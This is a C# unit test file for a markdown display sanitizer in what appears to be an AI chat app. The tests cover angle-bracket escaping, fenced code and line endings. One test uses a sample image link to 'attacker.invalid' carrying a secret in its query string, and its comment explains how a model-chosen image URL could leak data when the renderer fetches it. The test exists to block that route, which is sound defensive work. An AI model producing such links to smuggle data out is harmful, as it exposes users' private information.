using Microsoft.VisualStudio.TestTools.UnitTesting;

namespace QuickAI.UnitTests.Pages;

[TestClass]
public sealed class MarkdownDisplayTests
{
    private const char ZeroWidthSpace = '​';

    [TestMethod]
    [DataRow("O `Span<T>` no .NET", "O `Span<​T>` no .NET", DisplayName = "inline code")]
    [DataRow("**List<int>**", "**List<​int>**", DisplayName = "bold")]
    [DataRow("fim <b>", "fim <​b>", DisplayName = "raw HTML")]
    public void AngleBracketsOutsideCodeBlocksAreNotParsedAsHtml(string markdown, string expected)
    {
        Assert.AreEqual(expected, MarkdownDisplay.Prepare(markdown));
    }

    [TestMethod]
    [DataRow("```csharp\nSpan<int> s;\n```")]
    [DataRow("~~~\n![x](https://a)\n~~~")]
    [DataRow("   ```\nList<T>\n   ```")]
    public void FencedCodeIsLeftUnchanged(string markdown)
    {
        Assert.AreEqual(markdown, MarkdownDisplay.Prepare(markdown));
    }

    [TestMethod]
    public void IndentedFourSpacesIsNotAFence()
    {
        var display = MarkdownDisplay.Prepare("    ```\nList<T>");

        StringAssert.Contains(display, "List<" + ZeroWidthSpace + "T>");
    }

    [TestMethod]
    public void RemoteImagesAreNeverRendered()
    {
        // A model-chosen image URL would be fetched by the renderer and could leak data.
        var display = MarkdownDisplay.Prepare("![tracking](https://attacker.invalid/?q=secret)");

        Assert.IsFalse(display.Contains("![", System.StringComparison.Ordinal));
        StringAssert.Contains(display, "https://attacker.invalid/?q=secret");
    }

    [TestMethod]
    [DataRow("a\r\nb", "a\nb", DisplayName = "CRLF")]
    [DataRow("a\rb", "a\nb", DisplayName = "CR")]
    [DataRow("\r\nleading", "\nleading", DisplayName = "leading break")]
    public void LineEndingsAreNormalized(string markdown, string expected)
    {
        Assert.AreEqual(expected, MarkdownDisplay.Prepare(markdown));
    }

    [TestMethod]
    public void SingleLineJoinsTrimmedLines()
    {
        Assert.AreEqual("first second", MarkdownDisplay.SingleLine("  first \r\n\n second  "));
    }
}
